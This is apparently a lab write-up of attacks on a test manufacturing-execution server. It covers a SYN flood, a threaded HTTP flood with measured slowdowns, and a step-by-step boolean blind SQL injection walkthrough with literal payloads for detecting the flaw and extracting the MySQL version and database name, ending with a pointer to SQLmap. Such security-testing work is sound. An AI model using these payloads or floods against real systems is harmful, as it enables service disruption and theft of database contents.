# Implementation

## 1. SYN Flood.

### 1.1. The attack.

Using the python script `dos_syn.py`. It uses the library _scapy_ to create packets that are sent to the server from multiple ports (from port 5000 to port 50000) with a latency of 1 ms. 

### 1.2. Results.

Measured time that takes the MES server to process a response to a GET request on the home URL. Response times seem to increase, but this difference is so minimum (~1 ms) than it cannot be said that it is due to the attack or to random factors.

```sh
$ python GET_time.py 192.168.1.100 5000

GET request to http://192.168.1.100:5000
Response time = 19.3519592285 ms.

$ python GET_time.py 192.168.1.100 5000

GET request to http://192.168.1.100:5000
Response time = 21.2469100952 ms.


$ python GET_time.py 192.168.1.100 5000

GET request to http://192.168.1.100:5000
Response time = 20.5049514771 ms.

====================================================================

$ python GET_time.py 192.168.1.100 5000

GET request to http://192.168.1.100:5000
Response time = 21.9659805298 ms.

$ python GET_time.py 192.168.1.100 5000
GET request to http://192.168.1.100:5000
Response time = 22.6318836212 ms.

$ python GET_time.py 192.168.1.100 5000
GET request to http://192.168.1.100:5000
Response time = 22.8581428528 ms.

$ python GET_time.py 192.168.1.100 5000

GET request to http://192.168.1.100:5000
Response time = 21.9581127167 ms.
```

## 2. HTTP Flood.

### 2.1. The attack.

Using the python script `dos_http.py`. The attack function consists on an endless loop of GET requests sent to the server. To increase its magnitude, several threaded process which run such function are created. GET requests are send to the two URLs or the server that refer to the two tables in the database (orders and log).

### 2.2. Results.

Measured time that takes the MES server to process a response to a GET request on the home URL and at the _/orders_ page. HTTP flood proves to be much more effective than SYN flood.

```sh
$ cd other/

# Under normal conditions
$ python GET_time.py 192.168.1.100 5000

GET request to http://192.168.1.100:5000
Response time = 16.2539482117 ms.
GET request to http://192.168.1.100:5000/orders
Response time = 3.94582748413 ms.

# Under attack
$ python GET_time.py 192.168.1.100 5000

GET request to http://192.168.1.100:5000
Response time = 260.03408432 ms.
GET request to http://192.168.1.100:5000/orders
Response time = 417.051076889 ms.
```
 
## 3. Boolean SQL Injection into the database

Checking the vulnerability of the server app to SQL injection. Using Google Chrome _Advanced REST Client_ app to send requests or using the python script `auto_sqli.py`. 

### 3.1. Checking if the server is vulnerable.

 - Payload: `"test' or 1=1#"` or `' and 1=1--`. Check after with `1=2`.
 - These requests return TRUE and FALSE messages. The query _1=1_ is always true, so it will return a message from the app saying that everything is correct.  
 - The query _1=2_ allows to get the answer for a FALSE query.
 - If these results are obtained with such queries, then the server is vulnerable to SQL injection.

### 3.2. Checking the version of MySQL.

 - Payload: `"test’ or substring(@@version,1,1)=5#"`. Number _5_ at the end is the version number.
 - If the resulting message is TRUE, then MySQL version is 5. If it returns FALSE, try with 4 or other versions.

### 3.3. Getting the name of the database name length.

 - Payload: `“test’ or length(database())=3#”`. Number _3_ at the end is the length of the DB's name. Try different values until the return message is TRUE.

### 3.4. Getting the name of the database:

 - Payload: `"test’ or substring(database(),1,1)=’a’#"`. The _a_ at the end is the first letter tried. Try until the the return message is TRUE. Then, to go for the next letter: `"test’ or substring(database(),2,1)=’a’#"`

With the name of the database, it is possible to use the tool **SQLmap** of Kali Linux to get to the rest of the database: table names, column names and data.

